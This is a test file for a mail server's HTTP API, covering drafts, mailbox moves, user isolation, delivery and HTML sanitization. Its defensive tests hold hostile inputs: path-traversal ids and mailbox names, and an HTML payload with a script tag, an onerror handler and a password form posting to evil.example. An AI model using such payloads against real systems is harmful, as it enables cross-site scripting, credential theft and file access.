import { beforeAll, describe, expect, spyOn, test } from 'bun:test';
import { readdirSync } from 'node:fs';
import { MAILBOX_INBOX, STANDARD_MAILBOXES } from '@workspace/lib/constants/mailboxes';
import type { BulkResult } from '@workspace/lib/types/bulk';
import type { Email, EmailDraft, EmailSummary, MaildirMailbox } from '@workspace/lib/types/mail';
import { SSEventType } from '@workspace/lib/types/sse';
import { BUSY_MESSAGE, mailTransformRunner } from '../../lib/document/transform/runner';
import { getHome } from '../../lib/home';
import { MailDB } from '../../lib/mail/maildb';
import { MaildirStore } from '../../lib/mail/maildir-store';
import {
    deleteMessages,
    mailboxRows,
    mailRootOf,
    makeEml,
    moveMessages,
    seedMaildirFolder,
    setMessageFlags,
} from '../mail-test-helpers';
// Static import of '../lib/mailer/mailer' would trigger server-config module evaluation
// before './setup' sets EIGEN_DATA_ROOT. Dynamic-import it inside the test instead.
import { rejectionOf } from '../rejection-test-helpers';
import type { TestContext } from '../setup';
import {
    app,
    assertJson,
    authedRequest,
    collectSSE,
    eventually,
    findOrFail,
    getTestContext,
    listenOnPort,
    stopListening,
} from '../setup';

describe('Mail', () => {
    let ctx: TestContext;

    beforeAll(async () => {
        ctx = await getTestContext();
        // A store that finds a Maildir already there makes no standard folders, so it opens before a test seeds one.
        await getHome(ctx.alice.user.id);
    });

    const saveDraft = async (subject: string): Promise<EmailSummary> =>
        assertJson<EmailSummary>(
            await authedRequest(ctx.alice.user.sessionToken, `/mail/${ctx.alice.user.id}/message/draft`, {
                method: 'PUT',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ mail: { subject, text: 'body' } }),
            }),
        );

    const newFolder = (prefix: string): string => {
        const mailbox = `${prefix}-${crypto.randomUUID().slice(0, 8)}`;
        seedMaildirFolder(ctx.alice.user.id, mailbox);
        return mailbox;
    };

    const idsIn = async (mailbox: string): Promise<string[]> =>
        (
            await mailboxRows(
                await authedRequest(ctx.alice.user.sessionToken, `/mail/${ctx.alice.user.id}/mailbox/${mailbox}`),
            )
        ).map((row) => row.id);

    const move = async (id: string, mailbox: string): Promise<void> => {
        const res = await moveMessages(ctx.alice.user.sessionToken, ctx.alice.user.id, [id], mailbox);
        expect(await assertJson<BulkResult>(res)).toEqual({ failed: [] });
    };

    test('list mailboxes returns structure', async () => {
        const res = await authedRequest(ctx.alice.user.sessionToken, `/mail/${ctx.alice.user.id}/mailboxes`);
        const data = await assertJson<MaildirMailbox[]>(res);
        const inbox = findOrFail(data, (mailbox) => mailbox.path === MAILBOX_INBOX);
        expect(inbox.flags).toContain('\\Inbox');
    });

    test('open mailbox with invalid name returns 400', async () => {
        const res = await authedRequest(ctx.alice.user.sessionToken, `/mail/${ctx.alice.user.id}/mailbox/Bad..Name`);
        expect(res.status).toBe(400);
        expect(await res.text()).toContain('Invalid mailbox');
    });

    // The name check behind every mailbox route refuses these; without it they read as a folder that is missing.
    test.each([
        ['a .. traversal', '..%2F..%2Fetc'],
        ['a leading separator', '.etc'],
        ['a control character', 'test%00mailbox'],
        ['an empty segment', 'Projects..2026'],
    ])('open mailbox with %s returns 400', async (_name, mailboxPath) => {
        const res = await authedRequest(
            ctx.alice.user.sessionToken,
            `/mail/${ctx.alice.user.id}/mailbox/${mailboxPath}`,
        );
        expect(res.status).toBe(400);
        expect(await res.text()).toContain('Invalid mailbox');
    });

    test('get unknown mailbox returns 404', async () => {
        const res = await authedRequest(
            ctx.alice.user.sessionToken,
            `/mail/${ctx.alice.user.id}/mailbox/not-a-mailbox`,
        );
        expect(res.status).toBe(404);
        expect(await res.text()).toContain('not found');
    });

    test('marking an unknown message read changes nothing', async () => {
        const res = await setMessageFlags(ctx.alice.user.sessionToken, ctx.alice.user.id, ['non-existent-message'], {
            read: true,
        });
        expect(await assertJson<BulkResult>(res)).toEqual({ failed: [] });
    });

    test('draft creation returns draft with id', async () => {
        const data = await saveDraft('Integration draft');
        expect(data).toMatchObject({ subject: 'Integration draft', mailbox: 'Drafts', isDraft: true });

        const read = await assertJson<Email>(
            await authedRequest(ctx.alice.user.sessionToken, `/mail/${ctx.alice.user.id}/message/${data.id}`),
        );
        expect([read.id, read.subject]).toEqual([data.id, 'Integration draft']);
    });

    test('draft appears in drafts mailbox listing', async () => {
        const draft = await saveDraft('Listed draft');
        const res = await authedRequest(ctx.alice.user.sessionToken, `/mail/${ctx.alice.user.id}/mailbox/Drafts`);
        const data = await mailboxRows(res);
        expect(findOrFail(data, (mail) => mail.id === draft.id).subject).toBe('Listed draft');
    });

    test('public deliver endpoint returns 404 for unknown recipient', async () => {
        const eml = [
            'From: sender@example.com',
            'To: nobody@test.eigen.is',
            'Subject: Unknown recipient',
            '',
            'hello',
        ].join('\r\n');

        const res = await ctx.app.handle(
            new Request('http://localhost/mail/deliver/nobody@test.eigen.is', {
                method: 'POST',
                headers: { 'Content-Type': 'message/rfc822' },
                body: new TextEncoder().encode(eml).buffer,
            }),
        );

        expect(res.status).toBe(404);
        expect(await res.text()).toContain('Recipient');
    });

    // Caddy sets the header on every request it proxies, so it marks a caller from outside the host.
    test('a proxied delivery is refused and files nothing', async () => {
        const subject = `Forged ${crypto.randomUUID()}`;
        const res = await ctx.app.handle(
            new Request(`http://localhost/mail/deliver/${ctx.alice.user.email}`, {
                method: 'POST',
                headers: { 'Content-Type': 'message/rfc822', 'x-forwarded-for': '203.0.113.9' },
                body: makeEml(subject, { to: ctx.alice.user.email }),
            }),
        );
        expect(res.status).toBe(403);
        const inbox = await mailboxRows(
            await authedRequest(ctx.alice.user.sessionToken, `/mail/${ctx.alice.user.id}/mailbox/inbox`),
        );
        expect(inbox.filter((row) => row.subject === subject)).toEqual([]);
    });

    describe('Message Operations', () => {
        test('get specific message', async () => {
            const draft = await saveDraft('Operations Test');
            const res = await authedRequest(
                ctx.alice.user.sessionToken,
                `/mail/${ctx.alice.user.id}/message/${draft.id}`,
            );
            const data = await assertJson<EmailSummary>(res);
            expect(data.id).toBe(draft.id);
            expect(data.subject).toBe('Operations Test');
        });

        test('get non-existent message returns 404', async () => {
            const res = await authedRequest(
                ctx.alice.user.sessionToken,
                `/mail/${ctx.alice.user.id}/message/non-existent-id`,
            );
            expect(res.status).toBe(404);
        });

        const isRead = async (id: string) =>
            (
                await assertJson<Email>(
                    await authedRequest(ctx.alice.user.sessionToken, `/mail/${ctx.alice.user.id}/message/${id}`),
                )
            ).isRead;

        const markRead = async (id: string, read: boolean) => {
            const res = await setMessageFlags(ctx.alice.user.sessionToken, ctx.alice.user.id, [id], { read });
            expect(await assertJson<BulkResult>(res)).toEqual({ failed: [] });
        };

        test('mark message as unread', async () => {
            const draft = await saveDraft('Unread test');
            await markRead(draft.id, false);
            expect(await isRead(draft.id)).toBe(false);
        });

        // A draft is saved read, so the test marks it unread first: only the change back shows the read flag landing.
        test('mark message as read', async () => {
            const draft = await saveDraft('Read test');
            await markRead(draft.id, false);
            expect(await isRead(draft.id)).toBe(false);
            await markRead(draft.id, true);
            expect(await isRead(draft.id)).toBe(true);
        });

        test('move message to different mailbox', async () => {
            const draft = await saveDraft('Move test');
            const targetMailbox = newFolder('MoveTarget');
            await move(draft.id, targetMailbox);
            expect(await idsIn(targetMailbox)).toEqual([draft.id]);
        });

        test('delete message', async () => {
            const newDraftRes = await authedRequest(
                ctx.alice.user.sessionToken,
                `/mail/${ctx.alice.user.id}/message/draft`,
                {
                    method: 'PUT',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ mail: { subject: 'To Delete', text: 'Goodbye' } }),
                },
            );
            const newDraft = await assertJson<EmailSummary>(newDraftRes);

            const deleteRes = await deleteMessages(ctx.alice.user.sessionToken, ctx.alice.user.id, [newDraft.id]);
            expect(await assertJson<BulkResult>(deleteRes)).toEqual({ failed: [] });
        });

        test('update draft message', async () => {
            const draftRes = await authedRequest(
                ctx.alice.user.sessionToken,
                `/mail/${ctx.alice.user.id}/message/draft`,
                {
                    method: 'PUT',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ mail: { subject: 'Updated Draft', text: 'Updated body' } }),
                },
            );
            const draft = await assertJson<EmailSummary>(draftRes);
            expect(draft.subject).toBe('Updated Draft');
        });
    });

    describe('Cross-mailbox Operations', () => {
        const draftIn = async (mailbox: string): Promise<string> => {
            const draft = await saveDraft('Move Test');
            await move(draft.id, mailbox);
            return draft.id;
        };

        test('message exists in source mailbox', async () => {
            const sourceMailbox = newFolder('Source');
            const messageId = await draftIn(sourceMailbox);
            expect(await idsIn(sourceMailbox)).toEqual([messageId]);
        });

        test('move message removes from source and adds to target', async () => {
            const sourceMailbox = newFolder('Source');
            const targetMailbox = newFolder('Target');
            const messageId = await draftIn(sourceMailbox);

            await move(messageId, targetMailbox);
            expect(await idsIn(sourceMailbox)).toEqual([]);
            expect(await idsIn(targetMailbox)).toEqual([messageId]);
        });

        test('a move to Trash files the message in Trash', async () => {
            const sourceMailbox = newFolder('Source');
            const messageId = await draftIn(sourceMailbox);

            await move(messageId, 'Trash');
            expect(await idsIn('Trash')).toContain(messageId);
            expect(await idsIn(sourceMailbox)).toEqual([]);
        });
    });

    describe('Error Handling', () => {
        test('move to non-existent mailbox returns 404', async () => {
            const draftRes = await authedRequest(
                ctx.alice.user.sessionToken,
                `/mail/${ctx.alice.user.id}/message/draft`,
                {
                    method: 'PUT',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ mail: { subject: 'Move', text: 'Test' } }),
                },
            );
            const draft = await assertJson<EmailSummary>(draftRes);

            const res = await moveMessages(
                ctx.alice.user.sessionToken,
                ctx.alice.user.id,
                [draft.id],
                'NonExistentBox12345',
            );
            expect(res.status).toBe(404);
        });
    });

    describe('Cross-user isolation', () => {
        test('Bob has his own mailboxes', async () => {
            const res = await authedRequest(ctx.bob.user.sessionToken, `/mail/${ctx.bob.user.id}/mailboxes`);
            const paths = (await assertJson<MaildirMailbox[]>(res)).map((box) => box.path);
            expect(paths.slice(0, STANDARD_MAILBOXES.length)).toEqual([...STANDARD_MAILBOXES]);
        });

        test('ownerId spoofing is rejected with 403', async () => {
            const res = await authedRequest(ctx.bob.user.sessionToken, `/mail/${ctx.alice.user.id}/mailboxes`);
            expect(res.status).toBe(403);
        });
    });

    describe('Regression: client-chosen draft and attachment ids', () => {
        const putDraftRaw = (body: unknown) =>
            authedRequest(ctx.alice.user.sessionToken, `/mail/${ctx.alice.user.id}/message/draft`, {
                method: 'PUT',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify(body),
            });

        test('a draft id that escapes the Drafts mailbox is rejected and writes nothing', async () => {
            for (const id of ['../.Sent/cur/pwn', '../../.Sent/cur/pwn']) {
                const res = await putDraftRaw({ mail: { id, subject: 'Traversal', text: 'body' } });
                expect(res.status).toBe(400);
            }

            const entries = readdirSync(mailRootOf(ctx.alice.user.id), { recursive: true });
            expect(entries.filter((e) => String(e).includes('pwn'))).toEqual([]);
        });

        test('the id the server mints is accepted back on the next save', async () => {
            const created = await assertJson<EmailSummary>(
                await putDraftRaw({ mail: { subject: 'Round trip', text: 'body' } }),
            );
            const updated = await assertJson<EmailSummary>(
                await putDraftRaw({ mail: { id: created.id, subject: 'Round trip 2', text: 'body' } }),
            );
            expect(updated.id).toBe(created.id);
        });

        test('a staged-attachment temp id with a separator is rejected', async () => {
            const res = await putDraftRaw({
                mail: { subject: 'Temp traversal', text: 'body' },
                tempAttachmentIds: ['../../.Sent/cur/pwn'],
            });
            expect(res.status).toBe(400);
        });
    });

    test('send with failing SMTP returns 500 and keeps draft in Drafts', async () => {
        const draftRes = await authedRequest(ctx.alice.user.sessionToken, `/mail/${ctx.alice.user.id}/message/draft`, {
            method: 'PUT',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                mail: {
                    subject: 'SMTP failure test',
                    text: 'body',
                    to: {
                        value: [{ address: 'target@example.com', name: '' }],
                        html: 'target@example.com',
                        text: 'target@example.com',
                    },
                },
            }),
        });
        const draft = await assertJson<EmailSummary>(draftRes);

        const mailer = await import('../../lib/mailer/mailer');
        const spy = spyOn(mailer, 'trySendMail').mockResolvedValueOnce({ sent: false, refused: [] });

        try {
            const sendRes = await authedRequest(
                ctx.alice.user.sessionToken,
                `/mail/${ctx.alice.user.id}/message/send`,
                {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({
                        mail: {
                            id: draft.id,
                            subject: 'SMTP failure test',
                            text: 'body',
                            to: {
                                value: [{ address: 'target@example.com', name: '' }],
                                html: 'target@example.com',
                                text: 'target@example.com',
                            },
                        },
                    }),
                },
            );

            expect(sendRes.status).toBe(500);
            expect(await sendRes.text()).toContain('Failed to send');

            const draftsRes = await authedRequest(
                ctx.alice.user.sessionToken,
                `/mail/${ctx.alice.user.id}/mailbox/Drafts`,
            );
            const drafts = await mailboxRows(draftsRes);
            expect(drafts.some((d) => d.id === draft.id)).toBe(true);
        } finally {
            spy.mockRestore();
        }
    });

    // As when another tab or an IMAP client deletes the draft while the send is on the wire.
    test('a send whose draft is gone before it is filed tells no tab it reached Sent', async () => {
        const mail = {
            subject: 'Draft gone mid-send',
            text: 'body',
            to: { value: [{ address: 'target@example.com', name: '' }], text: 'target@example.com' },
        };
        const draftRes = await authedRequest(ctx.alice.user.sessionToken, `/mail/${ctx.alice.user.id}/message/draft`, {
            method: 'PUT',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ mail }),
        });
        const draft = await assertJson<EmailSummary>(draftRes);
        const home = await getHome(ctx.alice.user.id);
        const mailer = await import('../../lib/mailer/mailer');
        const spy = spyOn(mailer, 'trySendMail').mockImplementation(async () => {
            await home.mail.messagesDelete([draft.id]);
            return { sent: true, refused: [] };
        });
        const tab = await collectSSE(ctx.alice.user.id);
        try {
            const sendRes = await authedRequest(
                ctx.alice.user.sessionToken,
                `/mail/${ctx.alice.user.id}/message/send`,
                {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ mail: { ...mail, id: draft.id } }),
                },
            );
            expect(sendRes.status).toBe(200);
            const told = tab.events.flatMap((event) =>
                ('email' in event ? event.email.id : 'messageId' in event && event.messageId) === draft.id
                    ? [event.type]
                    : [],
            );
            expect(told).toEqual([SSEventType.MAIL_DRAFT_UPDATED, SSEventType.MAIL_DELETED]);
        } finally {
            tab.stop();
            spy.mockRestore();
        }
    });

    // An error would make the user send again, and the recipients would get the mail twice.
    test('a send whose filing into Sent fails still answers success', async () => {
        const mailer = await import('../../lib/mailer/mailer');
        const sent = spyOn(mailer, 'trySendMail').mockResolvedValue({ sent: true, refused: [] });
        const filing = spyOn(MailDB.prototype, 'updateFiles').mockImplementation(() => {
            throw new Error('SQLITE_IOERR');
        });
        try {
            const res = await authedRequest(ctx.alice.user.sessionToken, `/mail/${ctx.alice.user.id}/message/send`, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    mail: {
                        subject: 'Filing fails',
                        text: 'body',
                        to: { value: [{ address: 'target@example.com', name: '' }], text: 'target@example.com' },
                    },
                }),
            });
            expect(res.status).toBe(200);
            expect(sent).toHaveBeenCalledTimes(1);
        } finally {
            sent.mockRestore();
            filing.mockRestore();
        }
    });

    // Regression (audit P2-9): messageGet must return null (→404) ONLY for a genuine
    // cache-miss, and PROPAGATE real faults (unreadable/unparseable .eml, disk EIO) so
    // Elysia logs + 500s. Previously a triple swallow (messageGet/readAndParse/parseEml
    // → null) turned any fault on a visible message into a silent 404.
    describe('messageGet fault propagation', () => {
        test('unreadable .eml on a visible message returns 500, not a silent 404', async () => {
            // A draft gives us a summary row + a real .eml on disk (a message the user CAN see).
            const draftRes = await authedRequest(
                ctx.alice.user.sessionToken,
                `/mail/${ctx.alice.user.id}/message/draft`,
                {
                    method: 'PUT',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ mail: { subject: 'Fault propagation', text: 'body' } }),
                },
            );
            const draft = await assertJson<EmailSummary>(draftRes);

            // Simulate the .eml being unreadable on disk (disk EIO / missing file) for the read
            // messageGet performs — a genuine fault, not a cache-miss.
            const spy = spyOn(MaildirStore.prototype, 'getMessageFile').mockReturnValue(
                Bun.file('/nonexistent/eigen-p2-9-missing.eml'),
            );
            try {
                const res = await authedRequest(
                    ctx.alice.user.sessionToken,
                    `/mail/${ctx.alice.user.id}/message/${draft.id}`,
                );
                expect(res.status).toBe(500);
            } finally {
                spy.mockRestore();
            }
        });

        test('genuine cache-miss (no summary row) still returns 404', async () => {
            const res = await authedRequest(
                ctx.alice.user.sessionToken,
                `/mail/${ctx.alice.user.id}/message/no-such-message-id`,
            );
            expect(res.status).toBe(404);
        });
    });

    describe('Attachment download', () => {
        let messageId: string;

        beforeAll(async () => {
            const file = new File(['attachment-bytes'], 'download-me.txt', { type: 'text/plain' });
            const form = new FormData();
            form.append('file', file);
            const uploadRes = await authedRequest(
                ctx.alice.user.sessionToken,
                `/mail/${ctx.alice.user.id}/message/draft/attachment`,
                { method: 'POST', body: form },
            );
            const upload = await assertJson<{ tempId: string }>(uploadRes);

            const draftRes = await authedRequest(
                ctx.alice.user.sessionToken,
                `/mail/${ctx.alice.user.id}/message/draft`,
                {
                    method: 'PUT',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({
                        mail: { subject: 'Attachment download test', text: 'body' },
                        tempAttachmentIds: [upload.tempId],
                    }),
                },
            );
            const draft = await assertJson<EmailSummary>(draftRes);
            messageId = draft.id;
        });

        test('garbage :index is rejected with 422', async () => {
            const res = await authedRequest(
                ctx.alice.user.sessionToken,
                `/mail/${ctx.alice.user.id}/message/${messageId}/attachment/abc/download-me.txt`,
            );
            expect(res.status).toBe(422);
        });

        test('valid :index still serves the attachment', async () => {
            const res = await authedRequest(
                ctx.alice.user.sessionToken,
                `/mail/${ctx.alice.user.id}/message/${messageId}/attachment/0/download-me.txt`,
            );
            expect(res.status).toBe(200);
            expect(await res.text()).toBe('attachment-bytes');
        });
    });

    // The reader is the one surface that gets a body, so it is the one place the sanitizer runs.
    describe('The html a message route serves', () => {
        const HOSTILE =
            '<p>Hi</p><script>alert(1)</script><img src=x onerror="alert(2)">' +
            '<form action="https://evil.example/collect" method="post"><input name="password"></form>' +
            '<a href="https://ok.example" target="_blank">ok</a>';

        const messageHtml = async (messageId: string): Promise<string> => {
            const res = await authedRequest(
                ctx.alice.user.sessionToken,
                `/mail/${ctx.alice.user.id}/message/${messageId}`,
            );
            return (await assertJson<Email>(res)).html ?? '';
        };

        test('a delivered message is sanitized on the way out', async () => {
            const raw = [
                'From: attacker@example.com',
                `To: ${ctx.alice.user.email}`,
                'Subject: Hostile body',
                `Date: ${new Date().toUTCString()}`,
                'MIME-Version: 1.0',
                'Content-Type: text/html; charset=utf-8',
                '',
                HOSTILE,
            ].join('\r\n');
            const delivered = await app.handle(
                new Request(`http://localhost/mail/deliver/${ctx.alice.user.email}`, {
                    method: 'POST',
                    headers: { 'Content-Type': 'message/rfc822' },
                    body: raw,
                }),
            );
            expect(delivered.status).toBe(200);

            const inbox = await mailboxRows(
                await authedRequest(ctx.alice.user.sessionToken, `/mail/${ctx.alice.user.id}/mailbox/inbox`),
            );
            const message = findOrFail(inbox, (row) => row.subject === 'Hostile body');

            const html = await messageHtml(message.id);
            expect(html).toContain('<p>Hi</p>');
            expect(html).toContain('target="_blank"');
            expect(html).not.toContain('<script');
            expect(html).not.toContain('onerror');
            expect(html).not.toContain('<form');
            expect(html).not.toContain('evil.example');
        });

        const deliverHtml = async (subject: string): Promise<string> => {
            const message = makeEml(subject, { body: '<p>Hi</p>' }).replace('text/plain', 'text/html');
            const home = await getHome(ctx.alice.user.id);
            return home.mail.mailboxDeliver(Buffer.from(message));
        };

        test('a reader who leaves ends the cleaning of the message', async () => {
            const id = await deliverHtml('Left early');
            const started = Promise.withResolvers<AbortSignal | undefined>();
            const run = spyOn(mailTransformRunner, 'run').mockImplementation((_request, { signal }) => {
                started.resolve(signal);
                return new Promise(() => {});
            });
            try {
                const reader = new AbortController();
                const response = fetch(`http://localhost:${listenOnPort()}/mail/${ctx.alice.user.id}/message/${id}`, {
                    headers: { cookie: `better-auth.session_token=${ctx.alice.user.sessionToken}` },
                    signal: reader.signal,
                });
                const signal = await started.promise;
                expect(signal?.aborted).toBe(false);
                reader.abort();
                expect((await rejectionOf(response)).name).toBe('AbortError');
                await eventually(async () => signal?.aborted || undefined, 'the request to be aborted on the server');
            } finally {
                run.mockRestore();
                await stopListening();
            }
        });

        test('a full queue answers the busy 503', async () => {
            const id = await deliverHtml('Busy');
            const leave = new AbortController();
            // Two run and sixteen wait.
            const jobs = Array.from({ length: 18 }, () =>
                mailTransformRunner.run(
                    { kind: 'mail-body', documentType: 'mail', html: '<p>x</p>' },
                    { priority: 'foreground', deadlineMs: 5_000, admissionCostMs: 1, signal: leave.signal },
                ),
            );
            const res = await authedRequest(ctx.alice.user.sessionToken, `/mail/${ctx.alice.user.id}/message/${id}`);
            leave.abort();
            await Promise.all(jobs);
            expect(res.status).toBe(503);
            expect(await res.text()).toBe(BUSY_MESSAGE);
        });

        // Any program that reaches the Maildir can write a draft's file, so a draft reads through the reader too. Only the
        // save's answer echoes what this composer just sent.
        test('a draft and its sent copy read sanitized, and a save answers with the composer body', async () => {
            const saved = await assertJson<EmailDraft>(
                await authedRequest(ctx.alice.user.sessionToken, `/mail/${ctx.alice.user.id}/message/draft`, {
                    method: 'PUT',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ mail: { subject: 'Hostile draft', text: 'Hi', html: HOSTILE } }),
                }),
            );
            expect(saved.html).toBe(HOSTILE);
            const draftHtml = await messageHtml(saved.id);
            expect(draftHtml).toContain('<p>Hi</p>');
            expect(draftHtml).not.toContain('<script');

            const sent = await authedRequest(ctx.alice.user.sessionToken, `/mail/${ctx.alice.user.id}/message/send`, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    mail: {
                        id: saved.id,
                        subject: 'Hostile draft',
                        text: 'Hi',
                        html: HOSTILE,
                        to: {
                            value: [{ address: ctx.alice.user.email, name: 'Alice' }],
                            text: ctx.alice.user.email,
                        },
                    },
                }),
            });
            expect(sent.status).toBe(200);

            const html = await messageHtml(saved.id);
            expect(html).toContain('<p>Hi</p>');
            expect(html).not.toContain('<script');
            expect(html).not.toContain('onerror');
            expect(html).not.toContain('<form');
        });
    });
});
